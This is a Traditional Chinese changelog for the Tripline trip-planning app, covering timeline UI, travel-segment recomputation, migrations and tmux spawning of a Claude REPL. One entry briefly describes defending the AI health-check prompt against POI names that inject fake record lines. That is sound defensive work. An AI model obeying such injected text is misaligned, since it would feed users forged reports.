- **tp-request cold boot 首次 spawn 失敗（v2.55.52 follow-up）** — v2.55.52 的 `waitForRepl` readiness poll 上限 16s 對 warm boot（~2s）夠，但**冷開機**（長閒置後首次 claude spawn、plugin/MCP 首載）實測 >16s → timeout → kill session → 長閒置後第一筆 tp-request 失敗一次（約 10min 後 cron 暖開機自癒）。實測對照：kickstart 後首次 spawn 16s timeout 失敗、6 分鐘後暖開機 ~2s 成功。修法：(1) `waitForRepl` 上限 16s→90s（warm 一看到就緒訊號就回、不受影響；dead session 仍靠連續空 pane ~4s 早 bail）；(2) 就緒訊號放寬為「狀態列(bypass permissions) 或 input prompt(❯) 任一」— cold boot 下 MCP auth 檢查延後狀態列渲染，但 input prompt 先出現即代表可收輸入 → 提早偵測、不必空等狀態列。

## [2.55.52] - 2026-07-11

### Fixed
- **tp-request 佇列處理卡死（spawner 送指令沒提交）** — api-server（`scripts/tripline-api-server.ts`）用 detached tmux 起 claude REPL 跑 `/tp-request` 排空佇列，原本等固定 2.5s 後 `tmux send-keys '/tp-request' Enter` 一次送出。新版 Claude Code TUI 開機變慢（MCP auth 檢查 + plugin sync 常超過 2.5s）且 slash-command autocomplete 選單會攔截同 burst 送出的 Enter → 指令打進 input 但從沒提交（`$0.000` stuck session），`hasActiveSession` 把它當 active → blocking 後續所有 spawn 約 40 分鐘、使用者請求佇列不處理。
  - **修法**：（1）`waitForRepl` poll `capture-pane` 直到狀態列渲染（取代硬編碼 2.5s；session 已死時連續空 pane 提早 bail 不空燒 16s）。（2）`submitSkillCommand` 把 type 與 Enter 拆開：type 指令 → poll 確認落地 → 單獨送 Enter → poll 確認提交，未提交就重送（上限 3 次）。（3）`readPromptState` 三態判讀（`pending`/`submitted`/`unknown`）取「最後一個 prompt 行」（避免提交後 echo 進 transcript 的指令被整 pane grep false-positive），宣告提交成功一律要求正向 `submitted`（input 清空）訊號 — 撕裂殘幀（`unknown`）絕不當成功，杜絕「看不到 prompt 就以為提交」的 stuck-session 回歸。（4）readiness 或提交失敗一律 `kill-session`，消除 stuck-session-marked-active 的阻塞 blast radius。
  - **可測性**：pane 判讀 + orchestration 抽到 `scripts/lib/tmux-pane.ts`，用依賴注入（capture/sendKeys/sleep/log）餵腳本化 pane 序列做真行為測試（`tests/unit/tmux-pane.test.ts`）；server 端 wiring 用 source-grep 鎖不被誤改回一行合併 send-keys（`tests/unit/api-server-spawn-submit.test.ts`）。純 dev-ops script 修正，無 schema/API/前端變更、非 CF 部署（merge 後 kickstart launchd api-server 載新碼）。

## [2.55.51] - 2026-07-10

### Added
- **timeline 就地改起訖時間 + 備選一鍵升正選 + 依抵達時間重排** — 三合一 timeline 互動增強（mockup `docs/design-sessions/2026-07-10-entry-inline-time-promote.html`）：
  - **起訖時間 chip**：卡片 sub-line 的時間從唯讀改為可點膠囊（pencil；無時間顯示「設定時間」）。點擊 → portal 浮出小 popup（逃離 `.tp-rail-content` overflow 裁切，`position:fixed` 依 chip rect 定位），內含**共用 `TripTimePicker`** 的抵達／離開兩欄。改時間免進全編輯頁、收合狀態亦可改。**存檔於關閉時**（完成／outside-click）diff draft 與原值、只送有變欄位、一次 PATCH `/entries/:eid { start_time?, end_time? }`（起訖同批 → 後端只重排一次、不每 pick 一發）。
  - **備選升正選**：展開明細的備選景點卡加「設為正選」鈕 → PATCH `/entries/:eid/master { poiId }`，後端 swap master／alternate sort_order + mark segments stale（LWW；跨區距離提醒仍走全編輯頁）。
  - **依抵達時間重排（後端 `functions/api/_entry_sort.ts::resortDayByArrival`）**：互動改時間（inline 或全編輯頁 PATCH `/entries/:eid`）或互動新增景點（POST `/days/:num/entries`、POST `/poi-favorites/:id/add-to-trip`）後，後端以單一原子 SQL（`ROW_NUMBER` 依 `start_time` 升冪、無時間殿後、同時間 stable、`WHERE sort_order<>rank` 無寫入放大、race-free）重排當日 `sort_order`。手動拖曳（走 `/entries/batch` 顯式 sort_order）與 bulk 建立（import／clone／copy）**不觸發**。重排後前端 dispatch `entryUpdated` + `requestTravelRecompute` 重算車程。
  - **a11y**：為容納 sub-line 內可 focus 的時間 chip button，`.tp-rail-head` 改回無語意 `div`（滑鼠整列點展），toggle 語意 + `aria-expanded` + 鍵盤 focus 移到獨立 caret `<button>`（role=button 於 head 會依 WAI-ARIA 令子孫 presentational → 吞掉 chip）。

## [2.55.50] - 2026-07-10

### Removed
- **`trip_days.title` 欄位 DROP（每日 custom title 下線 Phase 2/2）** — migration 0085 `ALTER TABLE trip_days DROP COLUMN title`。Phase 1（v2.55.49）已移除全部程式碼引用並上線，現行 prod code 不再 SELECT/INSERT title → DROP 安全。純 DROP 無 backfill（dead 欄位、資料丟棄）。rollback 僅還原欄位結構（資料無法復原）。deploy-order：本 migration 必在 Phase 1 上線後才套（days summary SELECT 原明列 title，早套會讓舊 code no-such-column）。

## [2.55.49] - 2026-07-10

### Removed
- **每日 custom title（`trip_days.title`）下線 — day header 改以日期為主標** — 此欄位的編輯 UI 從未實作（使用者無法修改），保留只造成困惑。移除所有程式碼引用：days summary / buildAllDays payload、import / clone 寫入、audit rollback allowlist、前端 `Day`/`DaySummary` 型別 + `useTrip` 正規化、`DaySection` hero。header 由「custom title（title→區域 label→Day N）+ 區域 chip」改為「`DAY NN` eyebrow + 日期 headline（`2026-07-30（四）`，無日期則 `Day N`）」；區域 label 不再顯示於 header。孤兒 `.tp-hero-chip-muted` CSS 一併移除。
  - **部署分兩階段（deploy-order 安全）**：本次 Phase 1 只移除程式碼、`trip_days.title` 欄位留著休眠（days summary SELECT 原本明列 `title`，同一次 DROP 會讓部署窗口內舊 code `no such column`）。Phase 2（v2.55.50）確認 Phase 1 上線後才 `DROP COLUMN`。列印/分享面與 hero art（吃 entry 名）本就不用 day title，不受影響。

## [2.55.48] - 2026-07-10

### Changed
- **timeline「同一地點／免交通」marker 與交通膠囊視覺一致** — 原本收合 marker 是裸的圖釘＋淡字（無容器），與上下方有框的交通膠囊並排像兩個不同組件。改為採交通膠囊同一膠囊形狀（`--radius-full` + 同 padding），但用中性 `--color-line-strong` 描邊 + `--color-muted` 字（刻意不用 sage：sage 代表「有移動」，免交通要 recede）。此中性膠囊與對話框「同一地點」選項同語言 → timeline↔對話框↔編輯頁三面一致；膠囊化後觸控目標也變大。純 CSS，無資料/邏輯變更。

## [2.55.47] - 2026-07-10

### Fixed
- **桌機從編輯頁返回行程後、往上捲動被拉回原位** — 返回時的捲動位置還原（`restoreScrollTo`）每一個 animation frame 都重設 `scrollTop`，直到非同步內容長回原高度為止（約 0.75 秒），期間完全不讓位給使用者的手動捲動 → 使用者一往上捲就被硬拉回去。修法：還原迴圈偵測到使用者 `wheel` / `touchstart` 立即中止（`{ once: true }` 被動監聽），把捲動主導權交還使用者；正常返回情境不受影響（內容長回即結束、監聽清乾淨）。

## [2.55.46] - 2026-07-10

### Added
- **交通段可標記「同一地點・免交通」→ timeline 收合成「同一地點」** — 使用者可把一段連續同地停靠（如同一機場內兩停靠點：那覇機場 → 牛排屋88 機場店）手動標記為免交通，不再顯示自動算出的荒謬車程（兩點直線略過 1km walk/drive gate → 被算成開車 9.4 km／21 分）。收合 marker 用中性 muted（刻意不用 sage — sage 代表「有移動」，免交通要 recede）。
  - **兩個標記入口**（共用同一後端 flag + 同一 marker）：對話框（TravelPill 8-方式格下方獨立整列「同一地點・免交通」，非第 9 個晶片）＋編輯頁（EditEntryPage 交通段區塊 toggle switch + 恢復）。
  - 資料：`trip_segments.no_travel`（additive nullable，migration 0084）。`recompute` 見 `no_travel=1` 跳過不覆寫（同 manual-lock）；read path（days/_merge、segments GET）吐 `sameplace` marker；列印/分享面顯「同一地點」。clone / import-export 保留旗標。

## [2.55.45] - 2026-07-10

### Added
- **交通方式從 3 種擴充為 8 種細分方式（單軌 / 公車 / 地鐵 / 火車 / 高鐵 / 其他）** — TravelPill 點選對話框由駕車/步行/大眾運輸 3 選項，改為 8 晶片 2 欄網格。`mode` 維持 driving/walking/transit 三個 canonical（不動 CHECK 約束），細分存進新的 nullable `submode` 欄（migration 0083，additive）。
  - **單軌**：沖繩 Yui 單軌自動計算（`src/lib/yuiRail.ts` 19 站靜態表，walk→最近站 + 站間 + walk→目的地，0 次 API、直線 Haversine 估走路）。日本 Google Routes 無 transit 資料故用本地表。
  - **公車**：走 Google DRIVE 代理自動算（同駕車速度模型）。
  - **地鐵 / 火車 / 高鐵 / 其他**：手填分鐘，距離自動直線 Haversine。「其他」為自由輸入方式名（直接當顯示 label）。
  - **自動方式可手動覆寫**：對駕車/步行/單軌/公車手填分鐘 → 鎖定該值（🔒 source='manual'、距離改直線）＋出現「恢復自動計算」按鈕 → 點下重送不帶 min → 後端回自動算。
  - `recompute-travel` 重算現涵蓋自動 transit 方式（monorail 本地表 / bus DRIVE），guard 由 `mode != transit` 泛化為 `source IS NOT 'manual'`（手填鎖定不覆寫、自動方式會刷新）。CF 50-subrequest：單軌 0 API、公車每對 1 次 DRIVE，day-scope recompute 不爆量。
- **分享 / 列印的唯讀行程顯示具體交通方式** — `days?all=1` 與分享列印 read path 帶 `submode`，「單軌」段不再掉回 generic「大眾運輸」。

### Fixed
- **舊 3-mode 編輯器改交通不再把細分方式誤鎖成單軌** — EditEntryPage 的「大眾運輸」編輯器顯式送 `submode:null` 清除細分，否則後端 preserve-on-omit 保留舊 submode 並因帶 min 鎖成 manual → 使用者選 generic 卻得到鎖定的「單軌」標籤（adversarial review 發現的靜默資料損毀）。
- **AI 健檢提示大眾運輸時間可能為駕車估算** — 公車時間係 Google DRIVE 代理（日本無 transit 實時資料），健檢 prompt 標註此類段接續評估請保守，避免 AI 把樂觀估值當實測真值。
- **匯入的 segment min 對齊互動端 1–1440 上下界** — 越界值降為 null（不進健檢「權威來源」區塊）。

### Security
- submode（攻擊者可控自由文字）sanitize 補齊方向標記 LRM/RLM/ALM 剝除（API `sanitizeSubmode` + import `cleanSubmode` 兩條寫入邊界，sanitize-parity 契約有測鎖）。

## [2.55.44] - 2026-07-10

### Fixed
- **行程頁景點變更不再讓頁面「跳到不相關位置」——拖動排序 / 編輯 / 新增 / 跨天拖曳後留在原位**
  - 根因（拖曳）：dnd-kit 內建 autoScroll 在拖曳過程中會捲動主容器 `.app-shell-main` 去追被拖項（近容器邊緣時觸發，同日小幅 reorder 也常誤觸），drop 後 dnd-kit 又用無 `preventScroll` 的 `.focus()` 把項目 scrollIntoView 回來 → 拖完頁面停在別處。
  - 根因（編輯/新增）：各頁自建 `<AppShell>`（無持久 layout route），編輯/新增子頁返回 = TripPage 全新 mount、`.app-shell-main` scrollTop 歸零；既有 `?focus=<entryId>` 的 `scrollIntoView({ block:'center' })` 又把（本已在視野的）entry 硬拉到螢幕中央 → 視覺上「跳走」。
  - 修法：新增 `src/lib/preserveScroll.ts`。拖曳：onDragStart `captureDragScroll()` 記下開始前 scrollTop、onDragEnd double-rAF `restoreDragScroll()` 還原（抵消 autoScroll + focus-scroll）。導航：TripPage 掛 scroll listener 持續 `rememberScroll(tripId)`（不能等 unmount 才讀 — 屆時 timeline 已移除、scrollTop 被 clamp 成 0），返回 mount 時 `restoreScrollTo` bounded-retry 精準還原（等 async timeline 長高才站得住）。`?focus` fallback 的 `block` 由 `center` → `nearest`（已在視野就不硬捲）。
  - 走 module-level Map（跨 SPA mount 存活、整頁 reload 才清）→ 冷開 / 首訪不受影響，仍走預設 auto-locate。
  - 實測（真瀏覽器 390×844）：同日 reorder / 跨天拖曳 / 編輯往返 / 新增往返 四情境 scroll delta 皆 0。

## [2.55.43] - 2026-07-09

### Fixed
- **recompute-travel 幽靈車程清理改為 trip-wide — 每次觸發都清全 trip 孤兒段**
  - 根因：v2.55.39 的 stale-segment prune 只清「本次 recompute day scope 內」的段（`scopedEntryIds` guard）。`day=N` recompute 碰不到其他天殘留的幽靈段：某天 reorder 後，若之後只對別天觸發 recompute，該天的舊 `from→to` 非相鄰段永遠留著（琉球行程 Day 1 尾端「往那霸機場 40 分」即此類殘留）。
  - 修法：改載入「整個 trip」的 entries（`WHERE d.trip_id = ?` JOIN，取代 `day_id IN (...)`）建 `allTripPairKeys`（全 trip 現行相鄰對白名單）；prune 現在刪掉**任何**不在白名單的 segment，不再受 day scope 限制。Routes 仍只 compute scoped day → **subrequest 數不變**（仍 1 次 entries query）。
  - 效果：每個 recompute 觸發點（reorder / move / add / **刪景點** / self-heal，共約 13 處）都會 trip-wide 清幽靈；刪景點的 day-scoped recompute 也連帶清全 trip 孤兒。快取（`trip_segments`）保留不變。
  - 保留 v2.55.39 的同日 prune regression；新增 integration：只 recompute `day=1` 也清掉 `day=2` 的反向 orphan 段。

## [2.55.42] - 2026-07-09

### Changed
- **編輯景點頁「說明」欄移到起訖時間正下方** — 由原本在 POI 卡 / 備選之後改為緊接時間 section 下方（user request）。新欄位順序：起訖時間 → 說明 → POI 正選卡 → 備選 → 移動方式 → 刪除。DESIGN.md 同步；DOM 順序測試改鎖 time → desc → poi。

## [2.55.41] - 2026-07-09

### Added
- **編輯景點頁可編輯「說明」欄（`entry.description` 活動說明）** — 停留點的 entry-level 自由文字（`trip_entries.description`，AI 規劃時生成，例「放好行李休息一下，準備晚餐出門」）先前有顯示卻無編輯入口。EditEntryPage 新增「說明」section（全寬 textarea，autosave PATCH `/entries/:eid { description }`，純空白 → null 清除）。後端 `ALLOWED_FIELDS` + `textFields` 早已含 `description`，寫入路徑無需改。

### Changed
- **編輯景點頁「起訖時間」移到最上方** — 時間 section 由原本在 POI 卡下方改置於頁面最頂（user request），下接 POI 正選卡 → 備選 → 說明 → 移動方式。
- **起訖時間可設空值** — `TripTimePicker` 新增 opt-in `clearable` prop，popover 底部「清除時間」按鈕把值設回空 → `start_time`/`end_time` 寫 `null`（未定時段的停留點）。僅 EditEntryPage 啟用，其餘 4 處 picker 用法不受影響。DESIGN.md「Form Pages」同步記錄新欄位順序。

## [2.55.40] - 2026-07-09

### Removed
- **移除每日行程「注意事項」營業時間警示區塊** — DaySection 頂端「⚠️ 注意事項：」清單原由 `validateDay(timeline)` 前端即時比對停留 `startTime` vs POI `hours` 產生（例「東橫inn 那霸國際通美榮橋站（08:30）可能早於 營業時間」）。此警示為純前端計算、**無任何 DB 欄位**（entry 層 `trip_entries.note` 早於 migration 0078 移除），故無 schema / migration 變更。連同 `src/lib/validateDay.ts` 與對應單元測試（v2_31_77 camelCase read 的 validateDay 段、pr2-tokens 的注意事項 warning amber 段）一併刪除。

## [2.55.39] - 2026-07-09

### Fixed
- **recompute-travel 清掉 entry reorder 後的 stale `trip_segments` 幽靈車程**
  - 根因：`POST /api/trips/:id/recompute-travel` 只 upsert 目前逐日相鄰 pair，從不刪已不相鄰的舊段。entry reorder / cross-day move 後，舊 `from_entry_id → to_entry_id` row 仍留在 `trip_segments`；days API 以 `from_entry_id` 建 map 時可能讀到舊段，timeline 顯示 reorder 前的車程。
  - 修法：recompute 現在收集本次 day scope 的 entry set 與目前相鄰 pair set，batch 寫入時同步刪除 scope 內「已不相鄰」的舊 segments。`?day=N` 只清該日相關 entry，不碰其他天有效段。
  - response / audit diff 新增 `segmentsPruned`，方便確認本次清掉幾筆幽靈段。新增 integration regression：重排 `A,B,C → B,A,C` 後，舊 `A→B`、`B→C` 被刪，day2 segment 保留。

## [2.55.38] - 2026-07-09

### Fixed
- **daily-check prod data hygiene 掃描不再因 `no such column: te.title` 整段失敗** — `queryProdDataHygiene` 掃 test-marker leak 時 SELECT/LIKE 都引用 `te.title`，但 `trip_entries` 無 `title` 欄（entry 層自由文字在 `description`，migration 0078 後備註移到 per-POI），每日健檢的 dataHygiene 都回 warning + `SQLITE_ERROR`、掃描等於沒跑。改讀 `te.description`（`AS title` 保下游輸出不變）。同類「掃到不存在欄位」的 note cutover guard 只擋 `te.note` 沒擋 `te.title`，補一條 source-grep 斷言防復發。

## [2.55.37] - 2026-07-09

### Added
- **Flutter mobile OAuth client + account notification preferences API** — 新增 official `tripline-mobile` public PKCE client migration（loopback redirect、`offline_access` scope、可重跑 upsert），讓 Flutter app 不再卡在 backend client provisioning；新增 `/api/account/notifications` GET/PATCH，以 session auth 管理使用者通知偏好（行程更新、邀請、系統通知），預設全開、PATCH 僅接受 boolean 欄位、missing migration 時回穩定 DB error。+ migration/unit/API tests。

## [2.55.36] - 2026-07-09

### Fixed
- **交通方式對話框的遮罩蓋過 sticky header**（user 回報「遮罩不夠高」）— `.tp-travel-overlay` 是 `position: fixed; inset: 0; z-index: --z-modal(9000)`，本該蓋全螢幕，但 `TravelPillDialog` 原本 inline render 在 timeline 欄內 → day-section 動畫的 transformed ancestor 成為 `fixed` 的 containing block，遮罩被困在該欄、z-index 也升不過 sticky header（標題列 + DAY tabs，`--z-sticky-nav` 200），標題列/日期分頁露在遮罩之上。改 `createPortal` 到 `document.body`（與 `ConfirmModal` / `StopLightbox` 等 shared modal 同 idiom）逃出 transformed ancestor，遮罩才蓋得過 header；加 `typeof document` 守衛（非 DOM 環境 degrade 不硬 crash）。

## [2.55.35] - 2026-07-08

### Fixed
- **POI 中文自訂分類不再被誤顯成「景點」**（承 v2.55.34，okinawa-trip 真實資料抓到）— `pois.category` 真實資料同時有英文 Google `primaryType`（`fast_food_restaurant`）與 curated 中文 label（`拉麵`/`浮潛`/`當地特色`/`沖繩麵`，AI/人工塞）。v2.55.34 的 `poiCategoryLabel()` 一律過英文 keyword matcher，讀不懂中文 → 全歸 attraction → 把「拉麵」誤顯成「景點」。改為只放行「有 CJK/假名且無 ASCII 拉丁字母」的 curated label 原樣顯示，其餘（英文 primaryType、混合字串、數字/emoji/全形拉丁）一律過 whitelist 映射成乾淨中文 label：保證任何 ASCII 英文都不外露（含「拉麵 ramen」混合），非 curated 雜訊也收斂成景點而非原樣噴出。寫入路徑（`pois.type` CHECK 映射）不動。

## [2.55.34] - 2026-07-08

### Fixed
- **行程一覽還原上次檢視的行程與位置**（進 `/trips` 未帶 `?selected` 時）— 桌機記住上次看的行程 + 天（`dayNum`），回來直接停在原處，不用重選（`tripViewState` localStorage SoT，6 個月 TTL、壞資料 fail-closed；手機不還原）。
- **桌機景點編輯頁改備註返回時顯示新值**（原本 SPA 返回顯 stale、要 F5 才更新）— 根因是 `useAutosave.flush()` 撞到 onBlur 已觸發的 in-flight PATCH 時會即刻 return，返回的 days GET 讀到舊值。`flush()` 補上真正的 barrier：await 進行中的存檔完成後才返回 → 返回必見新備註。
- **編輯景點回前頁回到當下景點展開** — `goBack` 帶 `?focus=<entryId>`，`TimelineRail` 掛載即展開該景點（只認屬於本 rail 的 entry），只關編輯窗、停在原景點。
- **手機備註輸入不再誤觸整頁 reload** — `usePullToRefresh` 加 editable-target guard，點 `input`/`textarea`/contenteditable 不再被當成下拉更新手勢。

### Changed
- **車程「未更新」提示改為被動中性訊息、去紅字**（車程自 2026-07-06 self-healing 起已自動補算）— `TravelPill` stale chip 由紅字 ⚠「車程未更新」+ 手動「重新計算」鈕，改成柔 sage 底「車程重新計算中」status chip。手動鈕已冗餘（trigger 由 `TimelineRail` render 時自動觸發 `requestTravelRecompute`、refresh 由 helper 的 `segmentUpdated` 事件 → `useTripSegments` refetch 涵蓋），連同 `onRecompute` prop 一併移除。缺座標、self-healing 排除的 pair 則誠實顯示「缺座標，無法計算車程」，不假稱計算中。
- **車程重算狀態誠實化：唯讀 viewer / 持續 API 失敗改顯「車程待更新」**（承上，補「重新計算中」對不會自己好的情況的殘留誤導）— `travelRecompute` 記 auto 終端狀態（403 唯讀 → `blocked`、非 403 持續錯 → `failed`）+ dispatch `segmentRecomputeFailed` 事件，`getAutoRecomputeStatus()` 回報給 `TravelPill`。`TimelineRail` 監聽事件 re-render、依 day-scope 狀態傳 `recomputeStalled`：只有真的會自動補算的 pair 才顯「車程重新計算中」，停滯（唯讀 / 持續失敗）的顯「車程待更新」，不假稱系統正在算。
- **POI 分類不再露英文**（user 回報「有些英文分類」）— `pois.category` 存的是 Google `primaryType`（英文 snake_case，如 `tourist_attraction`），`TimelineRail` 備選卡與 `poiMeta`（搜尋結果 address 缺省時）曾直接顯示 → 新增 `poiCategoryLabel()` 映射成全站一致的 8 類中文 label（已是中文的自訂分類原樣顯示），與 `ExplorePage` 對齊。

## [2.55.33] - 2026-07-08

### Fixed
- **AI 健檢的距離/時間改吃行程表記錄值（trip_segments），不再自行估算**（user 回報「AI 健檢說的時程不對、行程看不到、距離與時間不正確」）
  - 根因：健檢 prompt 只給靜態指示、**沒給任何實際數字** → Claude 憑地理位置瞎估移動時間/距離 → 報出錯誤的 `timing`/`distance` 問題。行程表本身正確，錯的是健檢的估算來源。
  - `POST /api/trips/:id/health-check` 現在把 `trip_segments` 記錄的每段移動時間/距離（Google 實測值）+ master POI 名稱查出來、格式化嵌進 prompt，並下鐵則「距離時間一律以此區塊為準，嚴禁自行估算；標『未記錄』的段不得據此報問題」。
  - **transit 段修正**：`min` 有值、`distance_m=NULL` 是大眾運輸的合法狀態（days API 照樣顯示 `travel.min`），以往會被誤判「未記錄」而叫 Claude 別報 → 改成 time/distance 分開判斷，只有 `min` 缺才算沒記錄時間。
  - **POI 名稱淨化**（LLM01）：user/Google 可控名稱壓成單行 + 截 60 字，防止換行/假記錄行偽造健檢報告。
  - **dedup**：`ROW_NUMBER` 每 from_entry 只留最新一段（`updated_at DESC`），排除 entry reorder 後殘留、timeline 看不到的 stale 幽靈段（對齊 days API `Map<from_entry_id>` 每站一段模型）。
  - formatter 改用共用 `TRAVEL_MODE_LABEL`（對齊 `trip_segments.mode`，去 drift）；+5 integration tests（注入區塊 / 無段 / transit / 名稱淨化 / dedup）。

## [2.55.31] - 2026-07-08

### Added
- **加 Google 景點時，自動把營業時間 + 價位帶進備註**（user 回報「消費金額／訂位／營業時間目前都沒有」）
  - 加景點（搜尋分頁）確認時，對每個選取的 POI 打一次 Place Details（`/api/places/resolve`），把**營業時間**（`condenseHours` 壓縮）+ **價位**（Google `priceLevel` → ￥/￥￥/￥￥￥ 符號）寫進備註，取代原本只放地址。
  - **訂位資訊**：Google Places 無此欄位，抓不到 → 留白，由 user 在「編輯景點」頁自行補。
  - graceful：resolve 失敗（rate limit / 404 / kill switch）該 POI 不 enrich、備註 fallback 地址，不影響其他 POI 與整批加入。
  - `getPlaceDetails` field mask 加 `priceLevel`（與 rating/openingHours 同 Enterprise SKU，不升 tier 無額外費用）；`/places/resolve` 回傳擴充 `hours` + `priceLevel`。新增 `buildPoiNote` 純函數 + 7 unit tests。

## [2.55.30] - 2026-07-07

### Fixed
- **每日里程再修：末站幻影段不計入**（承 v2.55.28，user 回報里程仍不對）
  - v2.55.28 已改吃 segment 即時值，但 `getTotalKm` 仍**逐 entry** 累加 → 末站也算了 `entry.travel`（「離開當日」的殘留 snapshot，畫面上沒有對應 TravelPill）。實測沖繩 Day2 顯示 87km，實際 pill 加總只有 62km（末站 entry 帶幻影 25.5km — 換日/刪站的殘留段）。
  - `getTotalKm` 改成只累加**相鄰 pair**（i=1..n-1），末站不帶「前往下一站」段 → 每日里程 = 當日所有 TravelPill 距離之和，一一對齊。實測 Day2 87→62、Day1 31→30，其餘天不變。
  - 順修 review 抓到的反向落差：fresh transit 段（`computed_at` 有值但 `distanceM=null`，因不打 API）pill 走 `segment?.distanceM ?? distanceM` 顯示 snapshot，原本 `getTotalKm` 一律 `continue` → hero 少算而 pill 有顯示。改成缺距離時 fallback `prev.travel`，與 pill 完全一致。+3 regression tests。

## [2.55.29] - 2026-07-07

### Fixed
- **tp-request 大請求做不完 + session 無法驗屍**（request #237「調整每天午晚餐餐廳」兩次處理 session 死掉、user 等不到回應）
  - **Root cause**：`ORPHAN_MAX_AGE_MS=30min` 誤殺還在工作的大 request session（多天多景點搜尋 >30min）→ 反覆重做永遠做不完。30min 原為配合 token TTL(1h) 的保守值。
  - 修：orphan 上限 30→**90 分鐘**；SKILL.md 加「長工作每 ~40 分鐘重取 token」續命指引（skill 本就自跑 get-tripline-token，TTL 不再是壽命上限）+ 90 分鐘做不完應分批 reply 進度。
  - **可觀測性**：spawn 後 `tmux pipe-pane` 把 session 輸出寫進 `scripts/logs/<skill>/<session>.log` — 兩次驗屍都因 tmux buffer 即逝失敗，之後 orphan/crash 有屍可驗。
  - 純 mac mini ops（api-server 需重啟生效），不影響 CF Pages app。

## [2.55.28] - 2026-07-07

### Fixed
- **每日累積距離改吃車程即時值**（user 回報「累積距離有問題，應該動態抓」— 正確）
  - 原本 sum `entry.travel.distanceM`（day fetch 當下 snapshot）：車程重算完成後 TravelPill 走 segmentMap 立即更新，累積 km 卻停在舊 snapshot；刪除/搬移後 self-healing 補算的段完全沒被加總。
  - `getTotalKm` 改對齊 TravelPill v2.31.8 pattern：相鄰 pair 查 **segmentMap 即時值優先**（`segmentUpdated` 自動 refetch → 重算完 km 立即同步）、stale 段（`computed_at=NULL`）不計舊值、缺 row fallback snapshot。TripSegmentsContext 共用 fetch 零額外請求。+5 unit tests。

## [2.55.27] - 2026-07-07

### Added
- **行程景點拖拉可跨天**（user 要求；行程頁是連續捲動流，拖到視窗邊緣自動捲動到別天放下）
  - TripPage 統一 `DndContext`（原本每天的 rail 各自一個 context 只能同日排序）：dnd-kit 內建 autoScroll = 拖曳中頂/底邊緣自動捲頁跨天。
  - TimelineRail 雙模：`dndManaged` 下不自建 context，同日 reorder 改經 `useDndMonitor` 接（active/over 同日才處理，原 optimistic 邏輯不動）；跨天 drop 由 TripPage 處理 — `buildCrossDayMoves` 算 batch PATCH（`day_id` + 目標日插入位重排，來源日留 gap 不重排），成功後兩天顯式車程重算 + 各自 refetch + toast。獨立頁（EditEntryPage 等）維持自建 context 原行為。
  - **空日可拖入**：空日 render dashed 空槽「拖曳景點到這裡」（原本空日連 rail 都不 render — codex review P1）。
  - **collision 策略 `railItemsFirstCollision`**：sortable items 永遠優先於 rail container，修 codex P1 兩案 — 同日拖到 rail 空白 regress 成 no-op、單 item 天 tie 時插位變 append；空日（無 items）自然 fallback container。
  - 鍵盤 a11y：同日 keyboard reorder 照舊；跨天鍵盤操作走既有「移動到其他天」功能（⇅ 選天頁）。
  - +14 tests（buildCrossDayMoves ×6、collision ×3、雙模/空日 render ×3、DaySection harness 對齊 ×2 檔），全量 3464 綠。

## [2.55.26] - 2026-07-07

### Added
- **自訂景點頁可切換加入哪天**（user 要求：新增景點要可以選天）
  - 盤點：搜尋加入（AddStopPage v2.31.99）與收藏加入（AddPoiFavoriteToTripPage）已有選天；**自訂景點（AddCustomStopPage）URL `?day` 鎖死不可切**是唯一缺口。
  - 補同款 day picker chips（DAY NN + 日期）：切天走 URL replaceState，currentDay 與地圖 pre-fill 跟著重算；a11y tablist + source-grep 鎖測。

## [2.55.25] - 2026-07-07

### Changed
- **行程景點展開明細與卡片同寬 + iOS 式展開動畫**（user 要求）
  - 同寬：`.tp-rail-detail` 移除 56px（desktop）/ 44px（mobile）左縮排 — terracotta mockup 的 `.tp-stop-v-detail` 本為卡內同寬設計，原縮排是 code deviation，本次回歸 SoT。
  - iOS 式展開：`interpolate-size: allow-keywords` + `@starting-style` 讓 height:auto 從 0 平滑長開（320ms Apple bezier `cubic-bezier(0.2,0.8,0.2,1)`，height/margin/padding/opacity 同步)。`@supports` 分流：支援的瀏覽器關掉舊 fade keyframes 防疊跑，不支援者 fallback 原 160ms fade；`prefers-reduced-motion` 全關。收合維持條件 unmount（測試與 a11y 語意不變）。
  - source-grep 鎖測：同寬不可退回縮排、interpolate-size/@starting-style/apple bezier/reduced-motion 必在。

## [2.55.24] - 2026-07-07

### Changed
- **編輯行程頁：行程名稱欄位移到最上方**（user 要求；原順序 目的地→天數→名稱 改為 名稱→目的地→天數）
  - 純區塊搬移零行為變更（title hint 邏輯/state 不動）；mockup v2-counter-mobile + v3-desktop-twopane 同 PR 同步同順序；加 source-grep 順序鎖測。

## [2.55.23] - 2026-07-07

### Fixed
- **刪除景點確認框在 desktop 2-col 被地圖蓋住、遮罩蓋不到地圖**（user 截圖回報）
  - TimelineRail 的刪除 confirm 是唯一 inline 手寫 modal（`fixed inset:0 z:1000`）— desktop 2-col 下被祖先 transform/contain 困在左欄 stacking context：backdrop 只暗左欄、dialog 右半被 sticky 地圖 panel 切掉（取消鈕被吃）。
  - 改用 shared `ConfirmModal`（`createPortal` 到 body + `--z-modal` 9000），與全站其他刪除 confirm（trip-notes / favorites / trips-list / edit-trip）同 pattern；淨刪 82 行 inline 實作。順修 busy 語意：deleting 中 Escape/backdrop 不可關（對齊原 `!deleting` guard，DELETE 失敗 error 留在 modal 顯示 — codex review）。
  - testid 同步（`timeline-rail-delete-modal/confirm/cancel-*` → `confirm-modal(-confirm/-cancel)`），unit + e2e 全 grep 清乾淨。

## [2.55.22] - 2026-07-07

### Fixed
- **行程頁日期 tabs / 刪除確認 modal 視覺修正**（user 截圖回報）
  - 移除 `.tp-map-day-tabs` 右側 `mask-image` fade；最後一個 active date tab 不再被漸層切掉。保留水平 scroll 與隱藏 scrollbar 行為。
  - `ConfirmModal` backdrop 改用 `--z-modal`（9000）而非寫死 1100，刪除確認 dialog 現在能壓過地圖、日期 tabs 與 sticky header。
  - 補 `ConfirmModal` z-index regression test，並把 day tabs 測試改成鎖定「可 scroll、無 mask fade」的新 contract。
- **trip_entries.title 徹底退場**（user 要求 D1 table 欄位、API 程式、測試全部清除）
  - 新增 migration 0081 直接 `DROP COLUMN title`；目前 runtime API 的 `INSERT INTO trip_entries`、clone/import/copy/rollback/health-check 路徑不再讀寫 `trip_entries.title`。
  - entry create contract 改鎖 `name`；舊 `title` request 會回 400，避免欄位刪除後 silent fallback。
  - 前端新增/換點/favorite-to-trip payload 全改送 `name`，測試 helper 與 API assertions 移除 `title`，並補退場防回歸測試。
- **Windows 本機 test red 一併修復**
